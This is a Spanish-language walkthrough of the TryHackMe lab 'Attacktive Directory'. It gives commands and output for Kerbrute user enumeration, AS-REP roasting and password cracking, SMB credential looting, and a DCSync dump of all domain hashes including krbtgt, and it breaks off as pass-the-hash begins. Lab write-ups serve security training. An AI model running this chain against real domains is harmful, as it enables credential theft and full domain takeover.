Attacktive Directory es una máquina de TryHackMe que simula un entorno real de Active Directory para practicar técnicas de enumeración y ataque. Permite el uso de herramientas como Nmap, Kerbrute y SMBclient para obtener credenciales y explotar servicios. Es ideal para aprender los pasos del mundo real para comprometer un dominio Windows.

## 🕵️‍♂️ Enumeración

Para iniciar la fase de reconocimiento, realizamos un escaneo de puertos básico usando Nmap contra la máquina objetivo 10.64.147.141.  
El propósito de este escaneo es identificar puertos abiertos y servicios activos expuestos, lo que nos permitirá definir rutas de ataque iniciales.

```
nmap -p- --open -Pn -n -sS --min-rate 5000 -vvv -oN Scan <IP>
```

Salida:

```
PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
80/tcp    open  http             syn-ack ttl 126
88/tcp    open  kerberos-sec     syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
389/tcp   open  ldap             syn-ack ttl 126
445/tcp   open  microsoft-ds     syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
636/tcp   open  ldapssl          syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
3389/tcp  open  ms-wbt-server    syn-ack ttl 126
5985/tcp  open  wsman            syn-ack ttl 126
9389/tcp  open  adws             syn-ack ttl 126
47001/tcp open  winrm            syn-ack ttl 126
49664/tcp open  unknown          syn-ack ttl 126
49665/tcp open  unknown          syn-ack ttl 126
49666/tcp open  unknown          syn-ack ttl 126
49668/tcp open  unknown          syn-ack ttl 126
49669/tcp open  unknown          syn-ack ttl 126
49671/tcp open  unknown          syn-ack ttl 126
49672/tcp open  unknown          syn-ack ttl 126
49677/tcp open  unknown          syn-ack ttl 126
49687/tcp open  unknown          syn-ack ttl 126
49690/tcp open  unknown          syn-ack ttl 126
49701/tcp open  unknown          syn-ack ttl 126
```

---

## 🔎 Filtrando los puertos obtenidos

Después del escaneo inicial, notamos que la salida contiene una cantidad considerable de puertos y datos adicionales que no necesitamos.  
Para simplificar la información y trabajar solo con los puertos abiertos, filtramos la salida para extraer únicamente los números de puerto y presentarlos en un formato limpio y legible.  
Usamos una combinación de herramientas (sed, cut, paste o tr) para conservar solo la primera columna de cada línea — la que contiene el puerto — y darle formato CSV (valores separados por comas).

Método 1 – usando paste

```
batcat -l java port | sed -n "8,34p" | cut -d"/" -f1 | paste -sd,

```

Resultado:

```
53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,47001,49664,49665,49666,49668,49669,49671,49672,49677,49687,49690,49701

```

---

Método 2 – usando tr y sed

```
batcat -l java port | sed -n "8,34p" | cut -d"/" -f1 | tr '\n' ',' | sed 's/,$//'

```

Resultado:

```
53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,47001,49664,49665,49666,49668,49669,49671,49672,49677,49687,49690,49701

```

 Ambos métodos logran el mismo objetivo: extraer solo los números de puerto y eliminar todo el contenido irrelevante, generando una lista limpia que facilitará la enumeración posterior.

## 1.1 Enumeración

En esta fase, profundizamos en la recolección de información, enfocándonos en los servicios y características expuestas por los puertos identificados previamente. Para esto, usamos nuevamente Nmap, ya que esta herramienta ofrece una amplia colección de scripts NSE (Nmap Scripting Engine) diseñados específicamente para realizar tareas de enumeración avanzada.  
Estos scripts nos permiten obtener detalles adicionales sobre los servicios en ejecución, versiones, configuraciones, mecanismos de autenticación y posibles vectores de ataque presentes en el sistema objetivo.  
El objetivo de esta sección es enriquecer nuestra comprensión del entorno, identificar servicios vulnerables u obsoletos, y recopilar toda la información útil para la siguiente fase de explotación.

```
nmap -p53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,47001,49664,49665,49666,49668,49669,49671,49672,49677,49687,49690,49701  -sSVC -Pn -n --min-rate 5000 -vvv -oN port_script 10.64.131.60
```

Resultado:

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
80/tcp    open  http          syn-ack ttl 126 Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2025-11-25 20:51:21Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: spookysec.local0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: spookysec.local0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2025-11-25T20:52:27+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=AttacktiveDirectory.spookysec.local
| Issuer: commonName=AttacktiveDirectory.spookysec.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-11-24T20:21:38
| Not valid after:  2026-05-26T20:21:38
| MD5:   2794:abed:ad40:b70d:4e5f:012c:3c7b:d1a0
| SHA-1: cd83:f903:9902:1cde:e5bd:3291:81bc:7026:f1fa:9348
| -----BEGIN CERTIFICATE-----
| MIIDCjCCAfKgAwIBAgIQdzb22dGj/bdMeiBnRvvYpDANBgkqhkiG9w0BAQsFADAu
| MSwwKgYDVQQDEyNBdHRhY2t0aXZlRGlyZWN0b3J5LnNwb29reXNlYy5sb2NhbDAe
| Fw0yNTExMjQyMDIxMzhaFw0yNjA1MjYyMDIxMzhaMC4xLDAqBgNVBAMTI0F0dGFj
| a3RpdmVEaXJlY3Rvcnkuc3Bvb2t5c2VjLmxvY2FsMIIBIjANBgkqhkiG9w0BAQEF
| AAOCAQ8AMIIBCgKCAQEApK1FZwHDfYTqF547vg9qubQH2+CnLy76S6zuDqiJs0q3
| +XIr7osnCn3TNBbe4OLeCMM1hrtzwxkI3RZSi4QZ76IYR9/B9JDvGSO+E/1yw/FE
| NZYKrbmMCE9zIVL7igbj6lG+QChe6Kr+q1P/FYKwvCBMj367BX/kA5zPHJIfcjOo
| 1P1I95XhJehV45fcgtOiOCzNMx2owEoL83Gna9lWJf7ux1z9+JvTgczsRFzQbV7D
| RDXdJtr6Ndg05wmLjbb5/JjfFWg3u/+nVQVGBHO+wPAyDtEqhDIRBYbsy0+vudNy
| BWQpCb/eR/STtQ+kVWtQCYStHEng/vbqgacEGKHXgQIDAQABoyQwIjATBgNVHSUE
| DDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcNAQELBQADggEBAFZI
| LpE06D0mFpRK5DHb0CKhfbkJVGMcfgj2zpZf+37gSz9sznttYqYvL+n7xyEdA/CR
| rFEbHD08CoDMAYpnbqjBpof93i+cqHKUeEO22n2TnV9ltgoH6oXnYILR+Pf5bmXV
| Pk/FgAJ24EKr8S54MXCjdEtETq62o4nDGw5Pmek7aagzgy0gqGOLCJHtXTjJasNb
| nsf4ApRWwPkXs6vKWEkwJhE7B1W2DBm1J7WN1yZ24XdYFRlz7eQbdtnT9qxc5Dl2
| Q6tXCnXzVektzyoEZJjnQjtdH9YZbg5i8+KQ7c51fdeNLGSAixWkPMWO9xLq89JF
| lU7HpUg15/I66mxIHSE=
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: THM-AD
|   NetBIOS_Domain_Name: THM-AD
|   NetBIOS_Computer_Name: ATTACKTIVEDIREC
|   DNS_Domain_Name: spookysec.local
|   DNS_Computer_Name: AttacktiveDirectory.spookysec.local
|   Product_Version: 10.0.17763
|_  System_Time: 2025-11-25T20:52:18+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
47001/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49665/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49666/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49668/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49671/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49672/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49677/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49687/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49690/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49701/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: ATTACKTIVEDIREC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 38462/tcp): CLEAN (Couldn't connect)
|   Check 2 (port 21426/tcp): CLEAN (Couldn't connect)
|   Check 3 (port 48375/udp): CLEAN (Failed to receive data)
|   Check 4 (port 58282/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2025-11-25T20:52:18
|_  start_date: N/A
```

Datos clave obtenidos durante la enumeración con Nmap

Dentro de los resultados proporcionados por los scripts NSE, uno de los más relevantes fue `rdp-ntlm-info`, el cual expone información crítica sobre el entorno Windows consultado:

```
rdp-ntlm-info: 
|   Target_Name: THM-AD
|   NetBIOS_Domain_Name: THM-AD
|   NetBIOS_Computer_Name: ATTACKTIVEDIREC
|   DNS_Domain_Name: spookysec.local
|   DNS_Computer_Name: AttacktiveDirectory.spookysec.local
|   Product_Version: 10.0.17763
|_  System_Time: 2025-11-25T20:52:18+00:00

```

De esta información obtenemos detalles esenciales sobre el entorno de Active Directory, tales como:

- Nombre de dominio (DNS Domain Name)
    
- Nombre NetBIOS del dominio (NetBIOS Domain Name)
    
- Nombre NetBIOS del host (NetBIOS Computer Name)
    
- Nombre DNS completamente calificado del host (FQDN)
    

Estos elementos serán fundamentales en fases posteriores, ya que nos permitirán realizar una enumeración más precisa de usuarios, políticas y contraseñas, y también facilitarán la interacción con servicios como Kerberos, LDAP, SMB o RDP durante la explotación y la escalada de privilegios.

Guardamos los nombres de dominio en el archivo `/etc/hosts`, ya que Active Directory depende de una correcta resolución de nombres DNS para funcionar correctamente. Al registrar el dominio y el FQDN del DC, garantizamos que las herramientas puedan resolverlos correctamente y evitamos errores comunes como los relacionados con el KDC (Key Distribution Center) durante la autenticación Kerberos.

```
10.64.131.60 spookysec.local AttacktiveDirectory.spookysec.local THM-AD
```

## 1.2 Enumeración de usuarios con Kerbrute

En esta etapa, se nos proporciona una lista de posibles nombres de usuario junto con una lista de contraseñas. Sin embargo, para este procedimiento nos enfocamos únicamente en la lista de usuarios, con el objetivo de identificar cuáles de ellos realmente existen dentro del dominio de Active Directory.  
Para esto, usamos Kerbrute, una herramienta diseñada para interactuar con el servicio Kerberos y validar nombres de usuario sin conocer sus contraseñas. Esta técnica nos permite descubrir cuentas de dominio válidas solicitando TGTs (Ticket Granting Tickets), lo cual es extremadamente útil para preparar ataques posteriores como fuerza bruta dirigida, AS-REP Roasting o movimiento lateral.

Descargamos la lista de usuarios:

```
curl -LO https://raw.githubusercontent.com/Sq00ky/attacktive-directory-tools/master/userlist.txt
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  527k  100  527k    0     0  97289      0  0:00:05  0:00:05 --:--:--  140k
```

Una vez descargada, enumeramos usuarios con kerbrute:

```
kerbrute userenum -d spookysec.local --dc 10.64.131.60 userlist.txt
```

Resultado:

```

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: v1.0.3 (9dad6e1) - 11/25/25 - Ronnie Flathers @ropnop

2025/11/25 16:20:36 >  Using KDC(s):
2025/11/25 16:20:36 >  	10.64.131.60:88

2025/11/25 16:20:37 >  [+] VALID USERNAME:	james@spookysec.local
2025/11/25 16:20:43 >  [+] VALID USERNAME:	svc-admin@spookysec.local
2025/11/25 16:20:45 >  [+] VALID USERNAME:	James@spookysec.local
2025/11/25 16:20:46 >  [+] VALID USERNAME:	robin@spookysec.local
2025/11/25 16:21:05 >  [+] VALID USERNAME:	darkstar@spookysec.local
2025/11/25 16:21:16 >  [+] VALID USERNAME:	administrator@spookysec.local
2025/11/25 16:21:31 >  [+] VALID USERNAME:	backup@spookysec.local
2025/11/25 16:21:36 >  [+] VALID USERNAME:	paradox@spookysec.local
2025/11/25 16:22:07 >  [+] VALID USERNAME:	JAMES@spookysec.local
2025/11/25 16:22:18 >  [+] VALID USERNAME:	Robin@spookysec.local
2025/11/25 16:23:22 >  [+] VALID USERNAME:	Administrator@spookysec.local
2025/11/25 16:26:54 >  [+] VALID USERNAME:	Darkstar@spookysec.local
```

---

## 2. Explotación
    

2.1 AS-REP Roasting

Durante la enumeración inicial identificamos varios usuarios del dominio, incluyendo dos cuentas administrativas: `svc-admin` y `Administrator`.  
Con esta información, podemos ejecutar un ataque conocido como **AS-REP Roasting**.  
Este ataque se basa en identificar cuentas que tienen la preautenticación de Kerberos deshabilitada.  
Cuando una cuenta no requiere pre-auth, es posible solicitar una respuesta AS-REP al KDC que está cifrada únicamente con la contraseña del usuario, sin necesidad de autenticarse primero.  
Esto nos permite obtener un hash que puede ser crackeado offline, sin generar ruido adicional en el AD y sin requerir credenciales válidas dentro del dominio.

Guardamos los usuarios descubiertos en un archivo:

```bash
cat user | cut -d":" -f4 > username

james@spookysec.local
svc-admin@spookysec.local
James@spookysec.local
robin@spookysec.local
darkstar@spookysec.local
administrator@spookysec.local
backup@spookysec.local
paradox@spookysec.local
JAMES@spookysec.local
Robin@spookysec.local
Administrator@spookysec.local
Darkstar@spookysec.local
```

Ahora usamos la herramienta `GetNPUsers.py` de Impacket para identificar y enumerar los usuarios del dominio que tienen la preautenticación de Kerberos deshabilitada.

Este script permite solicitar un mensaje AS-REP sin credenciales válidas, siempre que la cuenta no requiera preautenticación.

Cuando esto ocurre, el controlador de dominio responde con un AS-REP cifrado con una clave derivada de la contraseña del usuario, la cual podemos capturar y almacenar en un formato compatible con herramientas como Hashcat para crackearla offline.

```
python /home/kayrat/Escritorio/herramientas/buda/bin/GetNPUsers.py spookysec.local/ -usersfile username.txt -format hashcat -outputfile hashes.asreproast -dc-ip 10.60.131.64
```

Resultado

```bash
[-] User james@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$svc-admin@spookysec.local@SPOOKYSEC.LOCAL:4b99ec14c32022919173f9e688cf2612$4245b4cf6ad83f4009412ad2b87d081bb0d6c74ed5cab611f4af13c468b82b78c9872ad9ecc0a02fc7e73a6685bf532ddc66ff23cee653b9ba228911f8066cdbf9787214e48a557c6c2ab3042cb8ed7b988508f6b44f4acdf9de2648ac5cd42586871414928f3f14e8c87e7c10bedc4b85c2313d64e82038598780bc552e3fe1fb36092bc94986f8a9c5568ac3de2cab46e19642a99385c0ec55e8f00c487ab482a4dad246e451d1fac5d6644a3aa729fd7c72dd83d71b101eadca17b3db1b978679670af8dea03117b7244291636882c61f183d8685261d2f5a3ab567650d03b9629f1c6822afb51e177626ac534417b90b
[-] User James@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User robin@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User darkstar@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User administrator@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User backup@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User paradox@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User JAMES@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Robin@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Administrator@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Darkstar@spookysec.local doesn't have UF_DONT_REQUIRE_PREAUTH set
```

Como resultado del análisis realizado con `GetNPUsers.py`, identificamos que el usuario `svc-admin` es la única cuenta del dominio con la preautenticación de Kerberos deshabilitada.

Esto significa que esta cuenta es vulnerable al ataque de **AS-REP Roasting**, porque el KDC nos permite obtener un mensaje AS-REP cifrado sin autenticarnos primero.

A partir de este AS-REP, podemos extraer un hash en un formato compatible con herramientas como Hashcat e intentar crackear la contraseña offline.

## 2.2 Cracking de Contraseñas

Para proceder a crackear el hash obtenido mediante AS-REP Roasting, primero descargamos el diccionario proporcionado por el laboratorio, que contiene un conjunto de posibles contraseñas usadas en este entorno:

```bash
curl -LO https://raw.githubusercontent.com/Sq00ky/attacktive-directory-tools/master/passwordlist.txt

```

Una vez descargado el diccionario, usamos John the Ripper (JTR) para intentar descifrar el hash de Kerberos extraído anteriormente. John soporta el formato `krb5asrep`, por lo que puede crackear estos hashes de forma rápida y eficiente.  
Ejecutamos el siguiente comando:

```bash
john --wordlist=passwordlist.txt hash

```

Después de cargar el hash y procesar el diccionario, JTR encuentra exitosamente la contraseña de la cuenta `svc-admin`:

```powershell
Loaded 1 password hash (krb5asrep, Kerberos 5 AS-REP etype 17/18/23)
Press 'q' or Ctrl-C to abort, almost any other key for status
management2005   ($krb5asrep$23$svc-admin@spookysec.local@SPOOKYSEC.LOCAL)
Session completed.

```

Como resultado, la contraseña crackeada es:

management2005

---

## 3. Enumeración SMB
    

Con credenciales válidas para la cuenta `svc-admin`, procedemos a enumerar los recursos compartidos expuestos por el servidor a través del protocolo SMB (Server Message Block).  
Para esto, usamos la herramienta `smbclient`, que nos permite listar los recursos compartidos disponibles y luego acceder a ellos para revisar su contenido.  
El primer paso es listar todos los recursos SMB publicados por el servidor objetivo:

```
 smbclient -L //10.64.131.60/ -U svc-admin
 
 Password for [WORKGROUP\svc-admin]:
```

Resultado:

```powershell
        Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	backup          Disk      
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share 
	SYSVOL          Disk      Logon server share
```

Al enumerar los recursos SMB disponibles, identificamos un recurso compartido inusual llamado `backup`, que llama la atención porque no es un recurso compartido estándar típico en este entorno.

Nos autenticamos a este recurso usando las credenciales de `svc-admin`, lo que nos permitió explorar su contenido.

```
 smbclient  //10.64.131.60/backup -U svc-admin 

Password for [WORKGROUP\svc-admin]:
```

Resultado:

```powershell
smb: \> ls
  .                                   D        0  Sat Apr  4 14:08:39 2020
  ..                                  D        0  Sat Apr  4 14:08:39 2020
  backup_credentials.txt              A       48  Sat Apr  4 14:08:53 2020

		8247551 blocks of size 4096. 3596746 blocks available
smb: \> get backup_credentials.txt 
getting file \backup_credentials.txt of size 48 as backup_credentials.txt (0.1 KiloBytes/sec) (average 0.1 KiloBytes/sec)
smb: \> exit
```

 Dentro del directorio encontramos un archivo de texto llamado `backup_credentials.txt`, cuyo nombre sugiere que podría contener información sensible relacionada con credenciales o configuraciones internas. Este tipo de hallazgo es especialmente relevante durante la post-explotación, ya que suele almacenar contraseñas, claves de acceso o información que puede facilitar la escalada de privilegios dentro del dominio.

Al revisar el contenido de `backup_credentials.txt`, observamos que los datos no estaban en texto plano, sino codificados en Base64. Este tipo de codificación se usa a menudo para ocultar superficialmente información sensible, así que procedimos a decodificarlo.  
Una vez decodificado, el archivo reveló un conjunto de credenciales correspondientes a una cuenta adicional dentro del dominio:

```
backup@spookysec.local : backup2517860

```

---

## 4. Post-Explotación
    

Ahora que tenemos nuevas credenciales, es razonable asumir que esta cuenta puede tener privilegios más altos que los que teníamos inicialmente. El nombre de usuario `backup` ya sugiere una función crítica dentro del entorno del dominio.  
Al analizar su propósito, podemos inferir que esta cuenta corresponde al mecanismo de respaldo del controlador de dominio. En muchos entornos, las cuentas de backup tienen permisos especiales diseñados para sincronizar o replicar información sensible de Active Directory como parte de tareas de mantenimiento y respaldo.  
En este caso, la cuenta `backup@spookysec.local` tiene un privilegio altamente significativo:

puede sincronizar todos los objetos y cambios de Active Directory, incluyendo los hashes de contraseñas de todas las cuentas del dominio.

Este tipo de permiso se conoce como:

DS-Replication-Get-Changes

DS-Replication-Get-Changes-All

DS-Replication-Get-Changes-In-Filtered-Set

 Estas capacidades son las mismas que utiliza un Controlador de Dominio para replicar información entre DCs. Por lo tanto:

Con estas credenciales, es posible realizar un **ataque DCSync**,

lo que nos permite extraer los hashes NTLM de cualquier cuenta del dominio, incluyendo:

- Usuarios estándar
    
- Cuentas de servicio
    
- Administradores de dominio
    
- Incluso la cuenta `krbtgt`
    

Esto implica que estamos muy cerca del control total del dominio.

Ejecutando el ataque DCSync con `secretsdump.py`

Usamos la herramienta `secretsdump.py` de Impacket para solicitar la replicación de los hashes del dominio:

```
impacket-secretsdump backup:backup2517860@10.64.131.60
```

Resultado:

```powershell
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:0e2eb8158c27bed09861033026be4c21:::
spookysec.local\skidy:1103:aad3b435b51404eeaad3b435b51404ee:5fe9353d4b96cc410b62cb7e11c57ba4:::
spookysec.local\breakerofthings:1104:aad3b435b51404eeaad3b435b51404ee:5fe9353d4b96cc410b62cb7e11c57ba4:::
spookysec.local\james:1105:aad3b435b51404eeaad3b435b51404ee:9448bf6aba63d154eb0c665071067b6b:::
spookysec.local\optional:1106:aad3b435b51404eeaad3b435b51404ee:436007d1c1550eaf41803f1272656c9e:::
spookysec.local\sherlocksec:1107:aad3b435b51404eeaad3b435b51404ee:b09d48380e99e9965416f0d7096b703b:::
spookysec.local\darkstar:1108:aad3b435b51404eeaad3b435b51404ee:cfd70af882d53d758a1612af78a646b7:::
spookysec.local\Ori:1109:aad3b435b51404eeaad3b435b51404ee:c930ba49f999305d9c00a8745433d62a:::
spookysec.local\robin:1110:aad3b435b51404eeaad3b435b51404ee:642744a46b9d4f6dff8942d23626e5bb:::
spookysec.local\paradox:1111:aad3b435b51404eeaad3b435b51404ee:048052193cfa6ea46b5a302319c0cff2:::
spookysec.local\Muirland:1112:aad3b435b51404eeaad3b435b51404ee:3db8b1419ae75a418b3aa12b8c0fb705:::
spookysec.local\horshark:1113:aad3b435b51404eeaad3b435b51404ee:41317db6bd1fb8c21c2fd2b675238664:::
spookysec.local\svc-admin:1114:aad3b435b51404eeaad3b435b51404ee:fc0f1e5359e372aa1f69147375ba6809:::
spookysec.local\backup:1118:aad3b435b51404eeaad3b435b51404ee:19741bde08e135f4b40f1ca9aab45538:::
spookysec.local\a-spooks:1601:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
ATTACKTIVEDIREC$:1000:aad3b435b51404eeaad3b435b51404ee:b4df86db816b84b5d1abc6af78e91e68:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:713955f08a8654fb8f70afe0e24bb50eed14e53c8b2274c0c701ad2948ee0f48
Administrator:aes128-cts-hmac-sha1-96:e9077719bc770aff5d8bfc2d54d226ae
Administrator:des-cbc-md5:2079ce0e5df189ad
krbtgt:aes256-cts-hmac-sha1-96:b52e11789ed6709423fd7276148cfed7dea6f189f3234ed0732725cd77f45afc
krbtgt:aes128-cts-hmac-sha1-96:e7301235ae62dd8884d9b890f38e3902
krbtgt:des-cbc-md5:b94f97e97fabbf5d
spookysec.local\skidy:aes256-cts-hmac-sha1-96:3ad697673edca12a01d5237f0bee628460f1e1c348469eba2c4a530ceb432b04
spookysec.local\skidy:aes128-cts-hmac-sha1-96:484d875e30a678b56856b0fef09e1233
spookysec.local\skidy:des-cbc-md5:b092a73e3d256b1f
spookysec.local\breakerofthings:aes256-cts-hmac-sha1-96:4c8a03aa7b52505aeef79cecd3cfd69082fb7eda429045e950e5783eb8be51e5
spookysec.local\breakerofthings:aes128-cts-hmac-sha1-96:38a1f7262634601d2df08b3a004da425
spookysec.local\breakerofthings:des-cbc-md5:7a976bbfab86b064
spookysec.local\james:aes256-cts-hmac-sha1-96:1bb2c7fdbecc9d33f303050d77b6bff0e74d0184b5acbd563c63c102da389112
spookysec.local\james:aes128-cts-hmac-sha1-96:08fea47e79d2b085dae0e95f86c763e6
spookysec.local\james:des-cbc-md5:dc971f4a91dce5e9
spookysec.local\optional:aes256-cts-hmac-sha1-96:fe0553c1f1fc93f90630b6e27e188522b08469dec913766ca5e16327f9a3ddfe
spookysec.local\optional:aes128-cts-hmac-sha1-96:02f4a47a426ba0dc8867b74e90c8d510
spookysec.local\optional:des-cbc-md5:8c6e2a8a615bd054
spookysec.local\sherlocksec:aes256-cts-hmac-sha1-96:80df417629b0ad286b94cadad65a5589c8caf948c1ba42c659bafb8f384cdecd
spookysec.local\sherlocksec:aes128-cts-hmac-sha1-96:c3db61690554a077946ecdabc7b4be0e
spookysec.local\sherlocksec:des-cbc-md5:08dca4cbbc3bb594
spookysec.local\darkstar:aes256-cts-hmac-sha1-96:35c78605606a6d63a40ea4779f15dbbf6d406cb218b2a57b70063c9fa7050499
spookysec.local\darkstar:aes128-cts-hmac-sha1-96:461b7d2356eee84b211767941dc893be
spookysec.local\darkstar:des-cbc-md5:758af4d061381cea
spookysec.local\Ori:aes256-cts-hmac-sha1-96:5534c1b0f98d82219ee4c1cc63cfd73a9416f5f6acfb88bc2bf2e54e94667067
spookysec.local\Ori:aes128-cts-hmac-sha1-96:5ee50856b24d48fddfc9da965737a25e
spookysec.local\Ori:des-cbc-md5:1c8f79864654cd4a
spookysec.local\robin:aes256-cts-hmac-sha1-96:8776bd64fcfcf3800df2f958d144ef72473bd89e310d7a6574f4635ff64b40a3
spookysec.local\robin:aes128-cts-hmac-sha1-96:733bf907e518d2334437eacb9e4033c8
spookysec.local\robin:des-cbc-md5:89a7c2fe7a5b9d64
spookysec.local\paradox:aes256-cts-hmac-sha1-96:64ff474f12aae00c596c1dce0cfc9584358d13fba827081afa7ae2225a5eb9a0
spookysec.local\paradox:aes128-cts-hmac-sha1-96:f09a5214e38285327bb9a7fed1db56b8
spookysec.local\paradox:des-cbc-md5:83988983f8b34019
spookysec.local\Muirland:aes256-cts-hmac-sha1-96:81db9a8a29221c5be13333559a554389e16a80382f1bab51247b95b58b370347
spookysec.local\Muirland:aes128-cts-hmac-sha1-96:2846fc7ba29b36ff6401781bc90e1aaa
spookysec.local\Muirland:des-cbc-md5:cb8a4a3431648c86
spookysec.local\horshark:aes256-cts-hmac-sha1-96:891e3ae9c420659cafb5a6237120b50f26481b6838b3efa6a171ae84dd11c166
spookysec.local\horshark:aes128-cts-hmac-sha1-96:c6f6248b932ffd75103677a15873837c
spookysec.local\horshark:des-cbc-md5:a823497a7f4c0157
spookysec.local\svc-admin:aes256-cts-hmac-sha1-96:effa9b7dd43e1e58db9ac68a4397822b5e68f8d29647911df20b626d82863518
spookysec.local\svc-admin:aes128-cts-hmac-sha1-96:aed45e45fda7e02e0b9b0ae87030b3ff
spookysec.local\svc-admin:des-cbc-md5:2c4543ef4646ea0d
spookysec.local\backup:aes256-cts-hmac-sha1-96:23566872a9951102d116224ea4ac8943483bf0efd74d61fda15d104829412922
spookysec.local\backup:aes128-cts-hmac-sha1-96:843ddb2aec9b7c1c5c0bf971c836d197
spookysec.local\backup:des-cbc-md5:d601e9469b2f6d89
spookysec.local\a-spooks:aes256-cts-hmac-sha1-96:cfd00f7ebd5ec38a5921a408834886f40a1f40cda656f38c93477fb4f6bd1242
spookysec.local\a-spooks:aes128-cts-hmac-sha1-96:31d65c2f73fb142ddc60e0f3843e2f68
spookysec.local\a-spooks:des-cbc-md5:e09e4683ef4a4ce9
ATTACKTIVEDIREC$:aes256-cts-hmac-sha1-96:a31e3933509322002252c0b93d065297621d02072d5a4d4b824cce889361fdb0
ATTACKTIVEDIREC$:aes128-cts-hmac-sha1-96:85aa04518239de0a211345b17c13dc50
ATTACKTIVEDIREC$:des-cbc-md5:3dd073df2a340dcd
[*] Cleaning up...
```

## 3.1 Autenticación mediante Pass-the-Hash (PtH)

Una vez que obtuvimos los hashes NTLM de los usuarios del dominio mediante el ataque DCSync, podemos autenticarnos sin necesidad de las contraseñas en texto plano.  
